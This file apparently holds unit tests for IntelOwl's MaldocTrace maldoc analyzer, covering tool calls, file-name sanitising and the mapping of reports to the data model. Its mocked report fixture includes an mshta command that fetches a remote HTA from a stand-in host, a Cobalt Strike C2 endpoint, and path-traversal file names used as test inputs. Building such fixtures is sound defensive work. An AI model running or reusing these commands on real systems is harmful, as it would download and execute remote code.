# This file is a part of IntelOwl https://github.com/intelowlproject/IntelOwl
# See the file 'LICENSE' for copying permission.

"""Unit tests for the MaldocTrace file analyzer."""

import copy
from types import SimpleNamespace
from unittest.mock import patch

from api_app.analyzers_manager.classes import FileAnalyzer
from api_app.analyzers_manager.exceptions import AnalyzerRunException
from api_app.analyzers_manager.file_analyzers.maldoctrace import MaldocTrace

from .base_test_class import BaseFileAnalyzerTest

ANALYZE = "api_app.analyzers_manager.file_analyzers.maldoctrace.maldoctrace.analyze_bytes"

# Trimmed from the report of a synthetic encrypted workbook (MaldocTrace 1.1.0),
# with a child report and a configuration added to cover the mapping.
REPORT = {
    "verdict": "malicious",
    "risk_score": 100,
    "verdict_reasons": [
        "+60 1 command(s) the document runs were recovered (first: mshta http://example.org/a.hta)"
    ],
    "commands": [
        {"id": "command-1", "command_line": "mshta http://example.org/a.hta", "attack": ["T1218.005"]},
        {"id": "command-2", "command_line": "mshta http://example.org/a.hta"},
    ],
    "static_findings": [{"kind": "hidden_macrosheet", "severity": "medium", "attack": ["T1564"]}],
    "indicators": [{"type": "url", "value": "http://example.org/a.hta"}],
    "schema_version": "1.11.0",
    "tool_version": "1.1.0",
    "format": "cfb",
    "status": "complete",
    "events": [{"type": "xlm_exec"}],
    "iocs": [{"type": "url", "value": "http://example.org/a.hta"}],
    "children": [
        {
            "source": "script_stage",
            "name": "stage.vbs",
            "report": {
                "verdict": "malicious",
                "commands": [{"command_line": "cmd.exe /c echo stage2", "attack": ["T1059.003"]}],
                "events": [{"type": "shell"}],
                "malware_configs": [
                    {
                        "family": "Cobalt Strike",
                        "confidence": "high",
                        "endpoints": [{"role": "c2", "host": "192.0.2.7", "url": "https://192.0.2.7/api"}],
                    },
                    {
                        "family": "PowerShell shellcode runner",
                        "confidence": "low",
                        "endpoints": [{"role": "download", "url": "http://example.org/" + "a" * 100}],
                    },
                ],
            },
        }
    ],
}


class TestMaldocTrace(BaseFileAnalyzerTest):
    """The call to the tool, the report returned and its mapping to the DataModel."""

    analyzer_class = MaldocTrace

    @classmethod
    def get_extra_config(cls):
        return {"timeout": 60, "additional_passwords": ["secret"], "verbose": False}

    @staticmethod
    def get_mocked_response():
        return [patch(ANALYZE, side_effect=lambda *a, **k: copy.deepcopy(REPORT))]

    @staticmethod
    def _analyzer(filename="invoice.xls", **config):
        """An analyzer on a fake file, with no job behind it."""
        analyzer = MaldocTrace(config={})
        analyzer.filename = filename
        analyzer.md5 = "9a0364b9e99bb480dd25e1f0284c8555"
        analyzer.read_file_bytes = lambda: b"content"
        for key, value in config.items():
            setattr(analyzer, key, value)
        return analyzer

    def test_parameters_reach_the_tool(self):
        """The time limit, the passwords and the file name are passed on."""
        with self.get_mocked_response()[0] as analyze:
            self._analyzer(timeout=30, additional_passwords=["a", "b"]).run()
        analyze.assert_called_once_with(b"content", name="invoice.xls", timeout="30s", passwords=["a", "b"])

    def test_the_name_cannot_leave_the_directory(self):
        """A hostile file name becomes a plain one that keeps its extension."""
        for name, safe in (
            ("../../etc/passwd", "passwd"),
            ("C:\\Users\\a\\invoice.vbs", "invoice.vbs"),
            ("a\x00b:c.js", "a_b_c.js"),
            ("..", "sample.bin"),
            ("", "sample.bin"),
            ("x" * 300 + ".hta", "x" * 96 + ".hta"),
        ):
            with self.subTest(name=name):
                self.assertEqual(self._analyzer(name)._safe_name(), safe)

    def test_verbose_sections_are_dropped_at_every_level(self):
        """Child reports are trimmed too, and `verbose` keeps everything."""
        with self._apply_patches(self.get_mocked_response()):
            report = self._analyzer().run()
            whole = self._analyzer(verbose=True).run()
        self.assertNotIn("events", report)
        self.assertNotIn("iocs", report)
        self.assertNotIn("events", report["children"][0]["report"])
        self.assertIn("indicators", report)
        self.assertEqual(whole, REPORT)

    def test_a_failed_run_raises(self):
        """Every way the tool can fail ends in an AnalyzerRunException."""
        for error in (
            RuntimeError("exited with status 1"),
            FileNotFoundError("no binary"),
            ValueError("bad JSON"),
        ):
            with (
                self.subTest(error=error),
                patch(ANALYZE, side_effect=error),
                self.assertRaisesRegex(AnalyzerRunException, str(error)),
            ):
                self._analyzer().run()

    # --- data model -------------------------------------------------------

    def _mapped(self, report):
        """What the analyzer writes to the DataModel for a report."""
        analyzer = self._analyzer()
        analyzer.report = SimpleNamespace(report=report)
        data_model = SimpleNamespace(
            evaluation=None,
            reliability=5,
            tags=None,
            malware_family=None,
            related_threats=[],
            file_information={},
        )
        with patch.object(FileAnalyzer, "_update_data_model", lambda *a, **k: None):
            analyzer._update_data_model(data_model)
        return data_model

    def test_a_malicious_file_is_mapped(self):
        """The verdict, family, endpoints, commands and techniques are kept."""
        dm = self._mapped(REPORT)
        self.assertEqual((dm.evaluation, dm.reliability, dm.tags), ("malicious", 8, ["malware"]))
        self.assertEqual(dm.malware_family, "Cobalt Strike")
        # The second address is longer than the field allows
        self.assertEqual(dm.related_threats, ["https://192.0.2.7/api"])
        info = dm.file_information
        self.assertEqual(info["commands"], ["mshta http://example.org/a.hta", "cmd.exe /c echo stage2"])
        self.assertEqual(info["attack_techniques"], ["T1059.003", "T1218.005", "T1564"])

    def test_other_verdicts_are_not_an_evaluation(self):
        """A "clean" is not "trusted", and "suspicious" is not "malicious"."""
        for verdict in ("clean", "suspicious"):
            with self.subTest(verdict=verdict):
                dm = self._mapped({"verdict": verdict, "risk_score": 10})
                self.assertIsNone(dm.evaluation)
                self.assertEqual(dm.file_information["verdict"], verdict)

    def test_an_unknown_verdict_creates_no_data_model(self):
        """An analysis that could not tell adds nothing to the job."""
        analyzer = self._analyzer()
        with patch.object(FileAnalyzer, "_do_create_data_model", lambda *a, **k: True):
            analyzer.report = SimpleNamespace(report={"verdict": "unknown"})
            self.assertFalse(analyzer._do_create_data_model())
            analyzer.report = SimpleNamespace(report=REPORT)
            self.assertTrue(analyzer._do_create_data_model())
